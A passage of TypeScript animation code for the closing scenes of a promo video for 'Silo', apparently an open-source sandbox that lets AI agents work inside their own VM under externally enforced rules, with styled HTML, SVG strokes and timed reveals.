                <span class="st-mono" style="font-size:20px;color:var(--st-ok);font-weight:600;">0</span>
              </div>
              <div style="display:flex;justify-content:space-between;align-items:center;">
                <span style="font-size:20px;color:var(--st-muted);">Holds (2)</span>
                <span class="st-mono" style="font-size:20px;color:var(--st-accent-hi);font-weight:600;">ci.yml denied · deploy approved</span>
              </div>
            </div>

            <!-- Team rules in Git + standard files -->
            <div class="st-well" style="padding:16px 20px;display:flex;align-items:center;justify-content:space-between;gap:12px;">
              <div style="display:flex;align-items:center;gap:10px;">
                ${E.svgIcon('gitpr', 21, 'var(--st-ok)')}
                <span style="font-size:20px;font-weight:600;color:var(--st-ink);">Teams share setups &amp; rules in Git</span>
              </div>
              <span class="st-mono" style="font-size:19px;color:var(--st-muted);">Standard files · no lock-in</span>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#ov6-hdr');
      const rw = root.querySelector<HTMLElement>('#ov6-rw');
      const limit = root.querySelector<HTMLElement>('#ov6-limit');
      const right = root.querySelector<HTMLElement>('#ov6-right');
      const arc = root.querySelector('#ov6-arc');
      const arrow = root.querySelector('#ov6-arrow');

      return (lt) => {
        E.reveal(hdr, lt, 0.0, { y: 16, dur: 0.5 });
        E.reveal(rw, lt, l0, { x: -18, y: 0, dur: 0.55 });
        const rwP = E.P(lt, l0 + 0.65, 1.15, E.easeOutQuint);
        E.setStrokeDraw(arc, 360, rwP);
        E.setOp(arrow, E.P(lt, l0 + 1.55, 0.3, E.easeOutQuart));

        E.reveal(limit, lt, l1 - 0.1, { y: 16, dur: 0.55 });
        E.reveal(right, lt, l2 - 0.15, { x: 20, y: 0, dur: 0.6 });
      };
    },

    // Scene 7: Summary & Dual-Audience CTA (4.5s silent hold)
    close(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div id="ov7-a" style="position:absolute;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;padding-bottom:64px;text-align:center;">
          <h2 class="st-serif" style="font-size:68px;line-height:1.18;max-width:1420px;">
            Full access inside its own computer.<br/>
            <span class="st-serif-gold">Your rules hold from outside.</span>
          </h2>
          <svg width="360" height="24" viewBox="0 0 360 24" style="margin-top:34px;">
            <line id="ov7-rule" x1="20" y1="12" x2="340" y2="12" stroke="var(--st-accent)" stroke-width="2.4" stroke-linecap="round"/>
          </svg>
        </div>

        <div id="ov7-b" style="position:absolute;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;padding-bottom:32px;text-align:center;visibility:hidden;opacity:0;">
          <div id="ov7-halo" style="position:absolute;width:660px;height:660px;border-radius:50%;background:radial-gradient(circle, var(--st-halo-amber), transparent 64%);pointer-events:none;"></div>
          <div style="display:flex;align-items:center;gap:28px;position:relative;z-index:2;color:var(--st-ink);">
            ${E.SILO_MARK(118, ['ov7-arc1', 'ov7-arc2', 'ov7-arc3'])}
            <span id="ov7-word" style="font-family:var(--sans);font-size:88px;font-weight:500;letter-spacing:-3.2px;color:var(--st-ink);">Silo</span>
          </div>

          <div id="ov7-sub" style="margin-top:24px;display:flex;flex-direction:column;align-items:center;gap:10px;position:relative;z-index:2;">
            <div style="font-size:30px;font-weight:500;color:var(--st-ink);">Full access inside. Your rules hold outside.</div>
            <div style="font-size:24px;font-weight:500;color:var(--st-muted);">Free and open source · Apple Silicon · macOS &amp; Linux VMs · Linux servers ahead</div>
          </div>

          <div id="ov7-urls" style="margin-top:28px;position:relative;z-index:2;">
            <div style="display:flex;flex-direction:column;align-items:center;gap:8px;">
              <div class="st-mono" style="font-size:28px;font-weight:600;color:var(--st-accent-hi);letter-spacing:0.03em;">silo.amontlabs.com</div>
              <div class="st-mono" style="font-size:20px;color:var(--st-muted);letter-spacing:0.04em;">github.com/amontlabs/silo &nbsp;·&nbsp; Threat model &amp; public plan</div>
            </div>
          </div>

          <div id="ov7-leader" style="margin-top:24px;padding:12px 24px;border-radius:999px;background:var(--st-accent-wash);border:1.4px solid var(--st-accent-border);font-size:21px;color:var(--st-ink);position:relative;z-index:2;">
            Running AI agents on your team? Share this with your engineering lead.
          </div>
        </div>
      `;

      const a = root.querySelector<HTMLElement>('#ov7-a');
      const rule = root.querySelector('#ov7-rule');
      const b = root.querySelector<HTMLElement>('#ov7-b');
      const halo = root.querySelector<HTMLElement>('#ov7-halo');
      const arc1 = root.querySelector('#ov7-arc1');
      const arc2 = root.querySelector('#ov7-arc2');
      const arc3 = root.querySelector('#ov7-arc3');
      const word = root.querySelector<HTMLElement>('#ov7-word');
      const sub = root.querySelector<HTMLElement>('#ov7-sub');
      const urls = root.querySelector<HTMLElement>('#ov7-urls');
      const leader = root.querySelector<HTMLElement>('#ov7-leader');
      const swapT = l1 - 0.15;

      return (lt, _gt, mt) => {
        E.beat(a, lt, l0 - 0.1, swapT, { inDur: 0.65, outDur: 0.55, yIn: 20, yOut: -18 });
        E.setStrokeDraw(rule, 320, E.P(lt, l0 + 0.5, 1.2, E.easeOutQuint));

        const bStart = swapT + 0.15;
        E.beat(b, lt, bStart, null, { inDur: 0.75, yIn: 18 });
        E.setStrokeDraw(arc1, 220, E.P(lt, bStart + 0.05, 0.9, E.easeOutQuint));
        E.setStrokeDraw(arc2, 155, E.P(lt, bStart + 0.2, 0.85, E.easeOutQuint));
        E.setStrokeDraw(arc3, 90, E.P(lt, bStart + 0.35, 0.8, E.easeOutQuint));
        E.reveal(word, lt, bStart + 0.2, { x: 16, y: 0, dur: 0.65 });
        E.reveal(sub, lt, bStart + 0.55, { y: 12, dur: 0.6 });
        E.reveal(urls, lt, bStart + 0.85, { y: 12, dur: 0.6 });
        E.reveal(leader, lt, bStart + 1.15, { y: 12, dur: 0.6 });
        E.setOp(halo, E.P(lt, bStart + 0.1, 1.0, E.easeOutQuint) * (0.86 + 0.14 * Math.sin(mt * 2.0)));
      };
    },
  },
};
